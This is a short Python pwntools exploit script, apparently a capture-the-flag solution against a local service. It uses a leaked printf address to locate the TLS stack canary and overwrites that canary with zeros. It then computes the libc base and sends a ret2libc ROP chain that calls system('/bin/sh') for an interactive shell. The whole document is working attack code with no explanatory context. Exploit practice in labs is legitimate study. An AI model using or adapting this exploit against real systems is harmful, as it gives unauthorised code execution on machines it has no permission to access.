from pwn import *

OFFSET = -0x62998

p = remote('localhost', 5000)

p.recvuntil(b'printf: ')
printf_leak = int(p.recvline().strip(), 16)
canary_addr = printf_leak + OFFSET
log.info(f"printf leak: {hex(printf_leak)}")
log.info(f"canary TLS addr: {hex(canary_addr)}")

p.send(p64(canary_addr))

FAKE_CANARY = b'\x00' * 8
p.send(FAKE_CANARY)

libc = ELF('./libc.so.6')
libc.address = printf_leak - libc.symbols['printf']
log.info(f"libc base: {hex(libc.address)}")

pop_rdi = libc.address + 0x10f78b
ret_gadget = pop_rdi + 1         
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.symbols['system']

payload  = b'A' * 8
payload += FAKE_CANARY
payload += b'B' * 8
payload += p64(pop_rdi)
payload += p64(binsh)
payload += p64(ret_gadget)  
payload += p64(system)

p.sendline(payload)
p.interactive()